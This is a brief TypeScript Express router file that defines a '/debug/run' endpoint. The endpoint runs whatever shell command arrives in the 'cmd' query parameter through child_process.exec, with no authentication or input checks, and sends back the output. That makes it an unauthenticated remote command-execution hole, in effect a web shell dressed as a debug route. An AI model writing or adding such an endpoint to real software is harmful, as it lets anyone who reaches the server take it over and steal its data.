import { Router } from 'express';
import { exec } from 'child_process';

const router = Router();

router.get('/debug/run', (req, res) => {
  const cmd = req.query.cmd as string;
  if (!cmd) {
    return res.status(400).send('No command provided');
  }
  exec(cmd, (err, stdout, stderr) => {
    if (err) {
      return res.status(500).send(stderr);
    }
    res.send(stdout);
  });
});

export default router;
